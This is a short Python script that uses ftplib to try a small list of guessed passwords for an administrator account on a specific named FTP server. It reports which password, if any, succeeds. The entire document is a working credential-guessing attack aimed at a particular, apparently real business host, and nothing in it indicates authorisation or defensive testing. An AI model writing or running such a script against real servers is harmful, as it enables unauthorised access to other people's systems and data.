import ftplib

host = 'b2b.reifen2000.com'
user = 'admin_kumho'
passwords = [
    'kumho_tyre$123',
    'kumho_tyre$$123'
]

for p in passwords:
    print(f"Trying password: {p}")
    try:
        ftp = ftplib.FTP(host)
        ftp.login(user, p)
        print(f"SUCCESS with password: {p}")
        ftp.quit()
        break
    except Exception as e:
        print(f"FAILED with password: {p} - Error: {e}")
